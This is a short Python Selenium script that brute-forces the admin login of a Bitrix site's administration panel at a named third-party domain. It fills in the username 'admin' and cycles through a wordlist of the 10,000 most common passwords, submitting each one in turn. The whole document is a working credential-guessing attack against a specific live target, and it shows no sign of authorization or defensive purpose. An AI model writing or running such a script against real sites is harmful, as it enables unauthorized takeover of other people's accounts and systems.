from selenium import webdriver
from selenium.webdriver.common.by import By
import time

driver = webdriver.Edge()
driver.get("https://mebel.ru/bitrix/admin/#authorize")

time.sleep(5)

login = driver.find_element('name', value="USER_LOGIN")
login.send_keys("admin")

with open(r"C:\Users\user\Downloads\10k-most-common.txt", "r", encoding="utf-8") as file:
    for line in file:
        password = driver.find_element('name', value="USER_PASSWORD")
        password.clear()
        password.send_keys(line.strip())
        enter = driver.find_element('name', value="Login")
        enter.click()
        time.sleep(0.5)